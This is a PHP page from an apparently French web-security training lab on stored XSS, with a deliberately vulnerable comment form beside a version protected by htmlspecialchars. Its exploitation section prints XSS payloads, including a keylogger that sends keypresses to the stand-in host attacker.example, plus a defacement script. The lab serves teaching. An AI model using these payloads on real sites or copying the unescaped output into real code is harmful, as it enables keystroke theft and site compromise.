<?php
// =============================================
// XSS STORED — Demo vulnérable intentionnelle
// =============================================

$vuln_msg = '';
$safe_msg  = '';

// Ajout commentaire vulnérable
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['vuln_author'])) {
    $author  = $_POST['vuln_author'];  // ⚠️ pas de sanitisation
    $content = $_POST['vuln_content']; // ⚠️ pas de sanitisation
    $stmt = $db->prepare("INSERT INTO comments (author, content) VALUES (?, ?)");
    $stmt->execute([$author, $content]);
    $vuln_msg = 'Commentaire ajouté (vulnérable).';
}

// Ajout commentaire sécurisé
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['safe_author'])) {
    $author  = htmlspecialchars($_POST['safe_author'],  ENT_QUOTES, 'UTF-8');
    $content = htmlspecialchars($_POST['safe_content'], ENT_QUOTES, 'UTF-8');
    $stmt = $db->prepare("INSERT INTO comments_safe (author, content) VALUES (?, ?)");
    $stmt->execute([$author, $content]);
    $safe_msg = 'Commentaire ajouté (sécurisé).';
}

// Reset
if (isset($_POST['reset_comments'])) {
    $db->exec("DELETE FROM comments");
    $db->exec("DELETE FROM comments_safe");
}

// Fetch comments
$comments      = $db->query("SELECT * FROM comments ORDER BY created_at DESC LIMIT 10")->fetchAll(PDO::FETCH_ASSOC);
$comments_safe = $db->query("SELECT * FROM comments_safe ORDER BY created_at DESC LIMIT 10")->fetchAll(PDO::FETCH_ASSOC);
?>

<div class="page-header">
    <span class="page-label">Failles Web — OWASP A03:2021</span>
    <h1 class="page-title">XSS Stored</h1>
    <p class="page-desc">
        Le XSS Stocké est la variante la plus dangereuse : le payload est sauvegardé en base de données
        et exécuté pour <strong>chaque utilisateur</strong> qui consulte la page.
    </p>
</div>

<div class="section">
    <div class="section-title">Qu'est-ce que le XSS Stored ?</div>
    <div class="theory-box">
        <p>
            Le <strong>XSS Stored</strong> (ou XSS persistant) est la variante la plus dangereuse du Cross-Site Scripting.
            L'attaquant injecte un payload JavaScript via un formulaire (commentaire, pseudo, description...),
            qui est <strong>sauvegardé en base de données</strong> et renvoyé dans le HTML à chaque chargement de la page.
        </p>
        <p style="margin-top:10px;">
            Contrairement au XSS Reflected, aucun lien piégé n'est nécessaire : le script s'exécute automatiquement
            pour <strong>tous les utilisateurs</strong> qui consultent la page infectée, y compris les administrateurs.
        </p>
    </div>
</div>

<div class="section">
    <div class="section-title">Théorie</div>
    <div class="theory-box">
        <h2>🧠 Différence avec le XSS Reflected</h2>
        <p>
            Contrairement au XSS Reflected, l'attaquant n'a pas besoin de faire cliquer sa victime sur un lien.
            Il <strong>poste une fois</strong> son payload (via un formulaire de commentaire, un pseudo, une description...)
            et le script s'exécute automatiquement pour tous les visiteurs.
        </p>
        <ul>
            <li>Un seul payload peut toucher <strong>des milliers d'utilisateurs</strong></li>
            <li>Utilisé pour créer des vers XSS (auto-propagation), voler des sessions en masse</li>
            <li>Attaque classique : champ "biographie" sur réseau social, commentaires de blog, messagerie</li>
        </ul>
    </div>
</div>

<!-- DEMO VULNERABE -->
<div class="section" id="demo-vuln">
    <div class="section-title">Démonstration — Version vulnérable</div>

    <div class="alert alert-danger">
        <span class="alert-icon">💀</span>
        <div>
            Postez ce payload en tant qu'auteur ou contenu :<br>
            <code>&lt;script&gt;alert('XSS Stored — Je touche tous les visiteurs!')&lt;/script&gt;</code><br>
            Ou un payload plus discret : <code>&lt;img src=x onerror="document.body.style.background='red'"&gt;</code>
        </div>
    </div>

    <div class="demo-zone">
        <div class="demo-header">
            <span class="demo-badge">Commentaires (vulnérables)</span>
            <span class="demo-warning">⚠️ Faille active</span>
        </div>
        <div class="demo-body">
            <?php if ($vuln_msg): ?>
            <div class="alert alert-warning mb-4"><span class="alert-icon">ℹ️</span><?= htmlspecialchars($vuln_msg) ?></div>
            <?php endif; ?>

            <form class="demo-form" method="POST" action="/?page=xss-stored#demo-vuln">
                <div class="form-group">
                    <label class="form-label">Auteur</label>
                    <input type="text" name="vuln_author" class="form-input" placeholder="Votre nom (ou un payload...)">
                </div>
                <div class="form-group">
                    <label class="form-label">Commentaire</label>
                    <textarea name="vuln_content" class="form-textarea" placeholder="Votre message..."></textarea>
                </div>
                <div>
                    <button type="submit" class="btn btn-danger">💬 Poster (vulnérable)</button>
                </div>
            </form>

            <?php if (!empty($comments)): ?>
            <div style="margin-top:20px;">
                <?php foreach ($comments as $c): ?>
                <div style="background:var(--bg3);border:1px solid var(--border2);border-radius:var(--radius);padding:12px 16px;margin-bottom:8px;">
                    <!-- ⚠️ VULNÉRABLE : affichage direct sans échappement -->
                    <div style="font-size:12px;color:var(--text-dim);margin-bottom:4px;font-family:var(--font-mono);">
                        <?= $c['author'] ?> — <?= $c['created_at'] ?>
                    </div>
                    <div><?= $c['content'] ?></div>
                </div>
                <?php endforeach; ?>
            </div>
            <?php else: ?>
            <div class="text-dim" style="margin-top:16px;font-size:13px;">Aucun commentaire. Soyez le premier... 😈</div>
            <?php endif; ?>
        </div>
    </div>
</div>

<!-- DEMO SECURISEE -->
<div class="section" id="demo-safe">
    <div class="section-title">Démonstration — Version sécurisée</div>
    <div class="demo-zone">
        <div class="demo-header">
            <span class="demo-badge" style="color:var(--green);">Commentaires (sécurisés)</span>
            <span style="font-family:var(--font-mono);font-size:10px;color:var(--green);background:rgba(34,211,160,.1);border:1px solid rgba(34,211,160,.25);padding:3px 10px;border-radius:20px;">✅ Protégé</span>
        </div>
        <div class="demo-body">
            <?php if ($safe_msg): ?>
            <div class="alert alert-success mb-4"><span class="alert-icon">✅</span><?= htmlspecialchars($safe_msg) ?></div>
            <?php endif; ?>

            <form class="demo-form" method="POST" action="/?page=xss-stored#demo-safe">
                <div class="form-group">
                    <label class="form-label">Auteur</label>
                    <input type="text" name="safe_author" class="form-input" placeholder="Votre nom">
                </div>
                <div class="form-group">
                    <label class="form-label">Commentaire</label>
                    <textarea name="safe_content" class="form-textarea" placeholder="Votre message..."></textarea>
                </div>
                <div>
                    <button type="submit" class="btn btn-success">💬 Poster (sécurisé)</button>
                </div>
            </form>

            <?php if (!empty($comments_safe)): ?>
            <div style="margin-top:20px;">
                <?php foreach ($comments_safe as $c): ?>
                <div style="background:var(--bg3);border:1px solid var(--border2);border-radius:var(--radius);padding:12px 16px;margin-bottom:8px;">
                    <!-- ✅ SÉCURISÉ : données déjà échappées à l'insertion OU affichées avec htmlspecialchars -->
                    <div style="font-size:12px;color:var(--text-dim);margin-bottom:4px;font-family:var(--font-mono);">
                        <?= htmlspecialchars($c['author'], ENT_QUOTES, 'UTF-8') ?> — <?= htmlspecialchars($c['created_at'], ENT_QUOTES, 'UTF-8') ?>
                    </div>
                    <div><?= htmlspecialchars($c['content'], ENT_QUOTES, 'UTF-8') ?></div>
                </div>
                <?php endforeach; ?>
            </div>
            <?php else: ?>
            <div class="text-dim" style="margin-top:16px;font-size:13px;">Aucun commentaire pour l'instant.</div>
            <?php endif; ?>
        </div>
    </div>

    <form method="POST" action="/?page=xss-stored#demo-safe" style="margin-top:12px;">
        <button type="submit" name="reset_comments" class="btn btn-ghost" style="font-size:12px;">🗑️ Réinitialiser tous les commentaires</button>
    </form>
</div>

<!-- EXPLOITATION -->
<div class="section">
    <div class="section-title">Comment exploiter cette faille</div>
    <div class="exploit-steps">
        <div class="exploit-step">
            <div class="exploit-step-num">1</div>
            <div class="exploit-step-content">
                <strong>Identifier un champ persisté</strong><br>
                Repérer un champ dont le contenu est sauvegardé et affiché ultérieurement : commentaires, pseudos, descriptions, messages.
            </div>
        </div>
        <div class="exploit-step">
            <div class="exploit-step-num">2</div>
            <div class="exploit-step-content">
                <strong>Injecter un keylogger</strong><br>
                <code>&lt;script&gt;document.onkeypress=e=&gt;fetch('https://attacker.example/?k='+e.key)&lt;/script&gt;</code><br>
                Chaque touche pressée par les visiteurs est envoyée à l'attaquant.
            </div>
        </div>
        <div class="exploit-step">
            <div class="exploit-step-num">3</div>
            <div class="exploit-step-content">
                <strong>Créer un ver XSS</strong><br>
                Le payload poste automatiquement le même commentaire malveillant au nom de la victime, se propageant à tous ses contacts.
            </div>
        </div>
        <div class="exploit-step">
            <div class="exploit-step-num">4</div>
            <div class="exploit-step-content">
                <strong>Défacement</strong><br>
                <code>&lt;script&gt;document.body.innerHTML='&lt;h1&gt;HACKED&lt;/h1&gt;'&lt;/script&gt;</code><br>
                Remplacer tout le contenu de la page pour tous les visiteurs.
            </div>
        </div>
    </div>
</div>

<!-- CODE COMPARE -->
<div class="section">
    <div class="section-title">Code vulnérable vs code sécurisé</div>
    <div class="code-compare">
        <div class="code-panel">
            <div class="code-panel-header vuln">💀 Vulnérable</div>
            <pre><code class="language-php">// ⚠️ Insertion sans nettoyage
$author  = $_POST['author'];
$content = $_POST['content'];

$stmt = $pdo->prepare(
    "INSERT INTO comments (author, content)
     VALUES (?, ?)"
);
$stmt->execute([$author, $content]);

// Affichage sans échappement
foreach ($comments as $c) {
    echo $c['author'];
    echo $c['content']; // 💥 XSS exécuté
}
</code></pre>
        </div>
        <div class="code-panel">
            <div class="code-panel-header safe">✅ Sécurisé</div>
            <pre><code class="language-php">// ✅ Option A : échapper à l'affichage
// (stocker brut, échapper à la sortie)
foreach ($comments as $c) {
    echo htmlspecialchars(
        $c['author'],
        ENT_QUOTES, 'UTF-8'
    );
    echo htmlspecialchars(
        $c['content'],
        ENT_QUOTES, 'UTF-8'
    );
}

// ✅ Option B : sanitiser à l'entrée
// (si HTML riche autorisé → utiliser HTMLPurifier)
require 'HTMLPurifier.auto.php';
$purifier = new HTMLPurifier();
$safe = $purifier->purify($_POST['content']);
</code></pre>
        </div>
    </div>
</div>
